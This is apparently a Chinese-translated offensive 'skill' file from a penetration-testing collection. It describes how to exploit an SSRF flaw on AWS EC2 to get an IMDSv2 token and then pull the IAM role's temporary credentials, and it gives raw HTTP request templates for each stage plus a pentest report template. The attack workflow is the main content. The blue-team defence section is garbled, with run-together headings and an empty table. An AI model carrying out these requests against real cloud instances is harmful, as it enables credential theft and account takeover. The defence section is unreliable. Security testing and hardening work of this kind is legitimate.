---
name: aws-imdsv2-ssrf-bypass
title: AWS IMDSv2 SSRF 绕过
description: 利用服务端请求伪造（SSRF）漏洞从实例元数据服务第 2 版（IMDSv2）中提取 AWS IAM 凭据。本技能详细说明当 SSRF 漏洞允许完全控制请求头与方法时，如何通过串联 HTTP 动词（先 PUT 再 GET）绕过 IMDSv2 的令牌要求。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [aws, ssrf, imds, imdsv2, cloud-security, credential-access, web-vulnerabilities]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/aws-imdsv2-ssrf-bypass/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AWS IMDSv2 SSRF 绕过

## 使用场景
- 当你已在 AWS EC2 实例上发现 SSRF 漏洞，但 IMDSv1 已被禁用，且该服务要求 IMDSv2 令牌时。
- 当 SSRF 向量赋予你足够的控制能力，可以发出 `PUT` 请求并指定自定义 HTTP 请求头时。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 已准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别限制

尝试向 `http://169.254.169.254/latest/meta-data/` 发出标准 IMDSv1 请求，会返回 `401 Unauthorized` 或要求提供令牌。这确认了 IMDSv2 已被强制启用。

### 阶段 2：生成令牌（PUT 请求）

IMDSv2 需要会话令牌。你必须利用 SSRF 向 `/latest/api/token` 发送 `PUT` 请求，并携带 `X-aws-ec2-metadata-token-ttl-seconds` 请求头。

```http
# 概念：推送 SSRF Payload 以请求令牌 PUT /latest/api/token HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token-ttl-seconds: 21600
```
*注意：如果 SSRF 仅允许 GET 请求，则通过这一特定方法绕过 IMDSv2 通常是不可能的，除非你拥有请求头注入/请求走私能力。*

### 阶段 3：提取元数据（GET 请求）

如果阶段 2 成功，响应将包含令牌字符串（例如 `AQAAAHN...`）。
随后你必须向元数据端点发出第二次 SSRF 请求（一个 `GET` 请求），通过 `X-aws-ec2-metadata-token` 请求头注入已获取的令牌。

```http
# GET /latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token: AQAAAHN...
```

### 阶段 4：窃取 IAM 密钥

从上一阶段识别出 IAM 角色名称，然后提取临时凭据。

```http
# GET /latest/meta-data/iam/security-credentials/<ROLE_NAME> HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token: AQAAAHN...
```
使用获取到的 `AccessKeyId`、`SecretAccessKey` 与 `Token` 配置你的本地 AWS CLI。

#### 决策点 🔀
```mermaid
flowchart TD
    A[Discover SSRF ] --> B{IMDS Version? ]}
    B -->|IMDSv1| C[Direct GET Request ]
    B -->|IMDSv2| D{SSRF Allows PUT & Headers? }
    D -->|Yes| E[Send PUT to get Token ]
    D -->|No| F[Bypass Failed - IMDSv2 Secure ]
    E --> G[Send GET with Token Header ]
    C & G --> H[Extract Credentials ]
```

## 🔵 蓝队检测与防御
- **全局强制 IMDSv2**：**限制跳数上限**：**限制 EC2 上的 IAM 角色**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Aws Imdsv2 Ssrf Bypass — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- AWS Docs: [Transition to IMDSv2](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
- HackTricks: [AWS Pentesting IMDS](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf#aws)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/aws-imdsv2-ssrf-bypass/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
